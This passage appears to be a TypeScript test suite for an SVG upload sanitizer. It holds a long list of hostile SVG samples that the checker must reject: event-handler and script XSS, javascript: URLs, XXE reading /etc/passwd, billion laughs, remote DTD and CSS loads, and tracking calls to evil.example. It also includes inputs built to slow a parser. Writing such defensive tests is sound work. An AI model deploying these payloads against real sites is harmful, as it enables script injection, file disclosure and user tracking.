    rejects(svg("<<rect/>"), "a < that does not start a tag");
  });

  it("a / inside a tag", () => {
    rejects(svg('<rect/ width="1">'), "a / inside a tag");
    rejects(`<svg/onload="alert(1)" ${NS} viewBox="0 0 1 1">`, "a / inside a tag");
  });

  it("text or a second element outside the root", () => {
    rejects(`${svg("")}trailing`, "text outside the <svg> element");
    rejects(`hello${svg("")}`, "text outside the <svg> element");
    rejects(`${svg("")}<script>alert(1)</script>`, "there is more than one root element");
    rejects(`${svg("")}${svg("")}`, "there is more than one root element");
  });

  it("a character that only some parsers treat as a space", () => {
    rejects(`<svg\u00a0onload="alert(1)" ${NS} viewBox="0 0 1 1"/>`, "the root element must be <svg>");
    rejects(svg('<rect\u2028onload="alert(1)"/>'), "is not allowed");
    rejects(svg('<rect width="1"\u00a0onload="alert(1)"/>'), "attributes must be separated by a space");
    rejects(svg('<rect width="1" \u000conload="alert(1)"/>'), "control character");
  });
});

describe("checkSvg", () => {
  it("names the first problem of a file that has several [81]", () => {
    rejects(svg('<rect/>\n<use href="https://evil.example/a#b"/>\n<script/>\n<rect onload="x"/>'), "href must be a #fragment: a link out of the file is not allowed (line 2)");
    rejects(svg('<rect/>\n<rect onload="x"/>\n<script/>'), "the attribute onload is not allowed: event handlers are refused (line 2)");
  });

  it("counts lines across \\n, \\r\\n and a lone \\r", () => {
    rejects(`<svg ${NS} viewBox="0 0 1 1">\r\n<g>\r\n</g>\r<script/>\n</svg>`, "<script> is not allowed (line 4)");
  });

  it("keeps a hostile name in a message short and printable", () => {
    const message = verdict(svg(`<${"x".repeat(500)}\u202e/>`));
    expect(message.length).toBeLessThan(120);
    expect(message).not.toContain("\u202e");
    expect(verdict(svg(`<rect ${"a".repeat(5000)}="1" ${"a".repeat(5000)}="2"/>`)).length).toBeLessThan(260);
    expect(verdict(svg(`<rect ${"on".repeat(5000)}="1"/>`)).length).toBeLessThan(260);
  });

  it("stays fast on input built to make a slow parser crawl", () => {
    const fill = (unit: string) => unit.repeat(Math.floor((MAX_SVG_BYTES - 200) / unit.length));
    const samples = [
      svg(`<style>${fill("/*")}</style>`),
      svg(`<style>${fill("url(#a) ")}</style>`),
      svg(`<text>${fill("&amp;")}</text>`),
      svg(`<text>${fill("&amp")}</text>`),
      svg(`<g>${fill(" ")}</g`),
      svg(`<g></g${fill(" ")}x>`),
      svg(`<rect ${fill('a="1" ')}/>`),
      svg(`<rect d="${fill("\t")}"/>`),
      svg(`<!--${fill("- ")}`),
      svg(fill("<g>")),
      svg(fill("<rect/>")),
      svg(fill("<")),
      `<?xml version="1.0"${fill(" ")}`,
      svg("", `viewBox="${fill("1 ")}"`),
      svg("", `width="${fill(" ")}1" height="1"`),
    ];
    for (const sample of samples) {
      const started = performance.now();
      verdict(sample);
      expect(performance.now() - started).toBeLessThan(1500);
    }
  });
});

describe("checkSvg rejects files that attack the page that shows them", () => {
  const X = `xmlns:xlink="http://www.w3.org/1999/xlink"`;
  const doc = (body: string, attrs = "") => `<svg ${NS} ${attrs} viewBox="0 0 100 100">${body}</svg>`;
  const samples: [string, string][] = [
    ["a load handler on the root", `<svg ${NS} onload="alert(document.domain)"/>`],
    ["an inline script", doc('<script type="text/javascript">alert(document.domain)</script>')],
    ["a script loaded from another site", doc('<script xlink:href="https://evil.example/x.js"/>', X)],
    ["a script link around a shape", doc('<a xlink:href="javascript:alert(1)"><rect width="100" height="100"/></a>', X)],
    ["HTML inside foreignObject", doc('<foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(1)"/></foreignObject>')],
    ["an HTML element by namespace", doc('<embed xmlns="http://www.w3.org/1999/xhtml" src="javascript:alert(1)"/>')],
    ["an HTML script through a prefix", doc("<h:script>alert(1)</h:script>", 'xmlns:h="http://www.w3.org/1999/xhtml"')],
    ["an animation that writes a script URL into href", doc('<a><animate attributeName="href" values="javascript:alert(1)"/><text>go</text></a>')],
    ["a set that adds an event handler", doc('<rect><set attributeName="onmouseover" to="alert(1)"/></rect>')],
    ["an error handler on an image", doc('<image href="x" onerror="alert(1)"/>')],
    ["an XML Events handler", doc('<handler xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load">alert(1)</handler>')],
    ["an SVG inside a data URL", doc('<image href="data:image/svg+xml,%3Csvg xmlns=%22http://www.w3.org/2000/svg%22 onload=%22alert(1)%22/%3E"/>')],
    ["a use of an SVG inside a data URL", doc(`<use href="data:image/svg+xml;base64,${Buffer.from(svg('<script id="x">alert(1)</script>')).toString("base64")}#x"/>`)],
    ["a sprite from another site", doc('<use xlink:href="https://evil.example/sprite.svg#icon"/>', X)],
    ["a tracking pixel", doc('<image width="1" height="1" href="https://evil.example/pixel.gif?c=1"/>')],
    ["a local file as an image", doc('<image xlink:href="file:///etc/passwd"/>', X)],
    ["a call back to the app's own API", doc('<image href="/api/v1/tasks?format=image"/>')],
    ["a filter that loads a picture", doc('<filter id="f"><feImage xlink:href="//evil.example/x.png"/></filter>', X)],
    ["a style sheet from another site", doc('<style>@import url("//evil.example/x.css");</style>')],
    ["a background that phones home", doc('<style>*{background:url("//evil.example/track")}</style>')],
    ["a font that phones home", doc("<style>@font-face{font-family:x;src:url(//evil.example/font.woff2)}</style>")],
    ["a binding in a style attribute", doc('<rect style="-moz-binding:url(//evil.example/xbl.xml#x)"/>')],
    ["a script URL as a paint", doc('<rect fill="url(javascript:alert(1))"/>')],
    ["a style sheet processing instruction", `<?xml version="1.0"?><?xml-stylesheet href="//evil.example/x.xsl" type="text/xsl"?>${doc("")}`],
    ["an external entity", `<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>${doc("<text>&xxe;</text>")}`],
    [
      "a billion laughs",
      `<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>${doc("<text>&c;</text>")}`,
    ],
    ["a parameter entity", `<!DOCTYPE svg [<!ENTITY % remote SYSTEM "https://evil.example/x.dtd">%remote;]>${doc("")}`],
    ["a script in UTF-7 clothing", `<?xml version="1.0" encoding="UTF-7"?>${doc("+ADw-script+AD4-alert(1)+ADw-/script+AD4-")}`],
    ["a base URL that moves every fragment to another site", doc('<use href="#a"/>', 'xml:base="https://evil.example/sprite.svg"')],
    ["an event handler after a line break inside the tag", doc('<rect\n\twidth="1"\n\tonpointerdown\n\t=\n\t"alert(1)"/>')],
    ["an event handler written with character references in its value", doc('<rect onclick="&#97;lert(1)"/>')],
    ["a second document after the first", `${doc("")}<svg ${NS} viewBox="0 0 1 1" onload="alert(1)"/>`],
    ["RDF metadata", doc('<metadata><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"/></metadata>')],
  ];

  it.each(samples)("%s", (_name, file) => {
    expect(verdict(file)).not.toBe("accepted");
  });

  it("and leaves markup that is only text alone", () => {
    expect(verdict(doc("<text>&lt;script&gt;alert(1)&lt;/script&gt; onload=x javascript:alert(1)</text><title>url(https://example.com) @import</title>"))).toBe("accepted");
    expect(verdict(doc("<style>@media (width &lt; 600px) { rect { fill: red } } a &gt; b {}</style>"))).toBe("accepted");
  });

  it("markup inside a style sheet, which an HTML parser would read as a way out of it", () => {
    rejects(doc("<style><![CDATA[ /* </style><script>alert(1)</script> */ ]]></style>"), "markup inside a <style> element");
    rejects(doc("<style>a{} &lt;script&gt;alert(1)&lt;/script&gt;</style>"), "markup inside a <style> element");
    rejects(doc("<style><![CDATA[<!-- a{} -->]]></style>"), "markup inside a <style> element");
  });
});

describe("looksLikeSvg", () => {
  it("is true for text whose first tag is <svg", () => {
    expect(looksLikeSvg(bytes(svg("")))).toBe(true);
    expect(looksLikeSvg(bytes("<svg>"))).toBe(true);
    expect(looksLikeSvg(bytes("<svg/>"))).toBe(true);
    expect(looksLikeSvg(bytes(`  \n<?xml version="1.0"?>\n<!-- a --> <!-- b -->\n${svg("")}`))).toBe(true);
    expect(looksLikeSvg(new Uint8Array([0xef, 0xbb, 0xbf, ...bytes(svg(""))]))).toBe(true);
  });

  it("is true for a file that opens with <!DOCTYPE svg, so the check can name the DOCTYPE", () => {
    expect(looksLikeSvg(bytes(`<?xml version="1.0"?><!DOCTYPE svg PUBLIC "x" "y">${svg("")}`))).toBe(true);
    expect(looksLikeSvg(bytes(`<!DOCTYPE html><html><svg/></html>`))).toBe(false);
  });

  it("is false for anything else", () => {
    expect(looksLikeSvg(bytes("%PDF-1.7 <svg"))).toBe(false);
    expect(looksLikeSvg(bytes("<html><svg/></html>"))).toBe(false);
    expect(looksLikeSvg(bytes("<svgx/>"))).toBe(false);
    expect(looksLikeSvg(bytes("<!-- <svg> "))).toBe(false);
    expect(looksLikeSvg(bytes(""))).toBe(false);
    expect(looksLikeSvg(new Uint8Array([0x3c, 0x73, 0x76, 0x67, 0x3e, 0xff]))).toBe(false);
    expect(looksLikeSvg(new Uint8Array([0xff, 0xfe, 0x3c, 0x00, 0x73, 0x00]))).toBe(false);
  });
});
